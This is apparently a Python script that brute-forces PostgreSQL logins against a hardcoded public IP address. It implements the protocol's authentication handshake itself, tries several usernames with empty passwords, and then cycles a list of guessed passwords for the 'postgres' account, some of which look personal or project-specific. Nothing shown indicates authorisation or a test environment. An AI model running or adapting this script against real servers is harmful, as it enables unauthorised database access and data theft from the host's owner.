import socket,struct,hashlib
HOST='145.223.18.198'; PORT=5432
def md5p(pw,u,salt): return 'md5'+hashlib.md5(hashlib.md5((pw+u).encode()).hexdigest().encode()+salt).hexdigest()
def try_login(user,pw,db='postgres'):
    params=b'user\x00'+user.encode()+b'\0database\x00'+db.encode()+b'\0\x00'
    msg=struct.pack('!ii',8+len(params),0x00030000)+params
    s=socket.create_connection((HOST,PORT),timeout=8)
    s.sendall(msg)
    d=s.recv(4096)
    if not d: return 'empty'
    t=d[0:1].decode('latin1')
    if t=='E': return 'E '+d[1:120].decode('latin1','replace')
    if t=='R':
        code=struct.unpack('!i',d[5:9])[0]
        if code==0: return 'AUTH-OK(no password)'
        if code==5:
            body=('md5'+md5p(pw,user,d[9:13])).encode()+b'\0'
            s.sendall(b'p'+struct.pack('!i',4+len(body))+body)
        elif code==3:
            body=pw.encode()+b'\0'
            s.sendall(b'p'+struct.pack('!i',4+len(body))+body)
        else:
            mechs=d[9:80].decode('latin1','replace')
            s.close(); return 'AUTH-METHOD-%d %s'%(code,mechs)
        r=s.recv(4096); s.close()
        if not r: return 'no-reply-after-auth'
        if r[0:1]==b'E': return 'E '+r[1:120].decode('latin1','replace')
        if r[0:1]==b'R' and struct.unpack('!i',r[5:9])[0]==0: return 'AUTH-OK'
        return '? '+repr(r[:80])
    return '?'+repr(d[:80])
print('probe', try_login('postgres','x'))
for u in ['postgres','vanna','finora','karyadata','admin']:
    print(u,'no-pw', try_login(u,''))
pws=['Manin123*','Manin@2024#','Lulu123*','Suriya@28','postgres','password','finora','vanna','karyadata','admin','123456','Manin1234','Test123*','redis','infisical']
for pw in pws:
    print('postgres',repr(pw), try_login('postgres',pw))
